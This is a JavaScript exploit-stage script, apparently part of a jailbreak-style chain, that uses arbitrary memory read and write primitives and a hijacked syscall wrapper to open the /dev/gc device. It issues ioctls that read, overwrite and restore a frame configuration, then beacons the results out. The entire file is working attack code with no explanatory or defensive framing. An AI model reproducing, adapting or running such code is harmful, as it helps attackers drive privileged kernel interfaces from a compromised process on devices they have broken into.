// probe289 — minimal P9 (frame-open config write + read-back + restore).
globalThis.POC_ROUNDS=3;
let P,R1,R2,W,F,fd=-1,oA=0,oS=0,fA=0,fS=0,r0=0,r1=0,r2=0,r3=0,e0=0;
function poc_prepare(){
 const s='/dev/gc';P=malloc(8);for(let i=0;i<s.length;i++)write8(P+i,s.charCodeAt(i));write8(P+s.length,0);
 R1=malloc(16);R2=malloc(16);W=malloc(16);F=malloc(72);
 for(let i=0;i<72;i++)write8(F+i,0);
 write32(F+48,0x80000000);write32(F+52,0x80000000);write32(F+56,0xc0011000);
 write32(F+4,0xc0026800);write32(F+8,0x278);write32(F+12,0xab);write32(F+16,0xc0031000);
}
function poc_run(){
 const t=native_context.targets,R=globalThis.POC_ROUND;
 if(R===0)return[{rax:5,address:t.syscall_wrapper,args:[P,2],tag:'o'},{address:t.errno_fn,args:[],tag:'e'}];
 if(R===1)return[
  {rax:54,address:t.syscall_wrapper,args:[fd,0x40108129,R1],tag:'a'},
  {rax:54,address:t.syscall_wrapper,args:[fd,0xc0488131,F],tag:'b'},
  {rax:54,address:t.syscall_wrapper,args:[fd,0x40108129,R2],tag:'c'},
  {address:t.errno_fn,args:[],tag:'e'}];
 write64(W,oA);write32(W+8,oS);write32(W+12,0);
 return[{rax:54,address:t.syscall_wrapper,args:[fd,0x80048128,W],tag:'d'},{address:t.errno_fn,args:[],tag:'e'}];
}
function poc_done(){
 const v=globalThis.POC_PREV,R=globalThis.POC_ROUND,b=native_context.stage.backing;
 if(R===0){fd=v[1]===null?-1:Number(BigInt.asIntN(64,v[1]));return false;}
 if(R===1){
  oA=BigInt(stage_view.getUint32(R1-b,true))|(BigInt(stage_view.getUint32(R1-b+4,true))<<32n);
  oS=stage_view.getUint32(R1-b+8,true)>>>0;
  fA=BigInt(stage_view.getUint32(R2-b,true))|(BigInt(stage_view.getUint32(R2-b+4,true))<<32n);
  fS=stage_view.getUint32(R2-b+8,true)>>>0;
  r0=v[1]===null?-2:Number(BigInt.asIntN(64,v[1]));
  r1=v[2]===null?-2:Number(BigInt.asIntN(64,v[2]));
  r2=v[3]===null?-2:Number(BigInt.asIntN(64,v[3]));
  try{e0=read_uint32(read_memory(Number(BigInt.asIntN(64,v[4])),4,'e'),0);}catch(x){e0=-3;}
 } else {r3=v[1]===null?-2:Number(BigInt.asIntN(64,v[1]));}
 return R+1>=3;
}
function poc_finish(){
 const h=v=>'0x'+v.toString(16);
 beacon('P289',`fd=${fd}|o=${h(oA)}/${h(BigInt(oS))}|a=${r0}/e${e0}|b=${r1}|c=${r2}|f=${h(fA)}/${h(BigInt(fS))}|d=${r3}`);
}
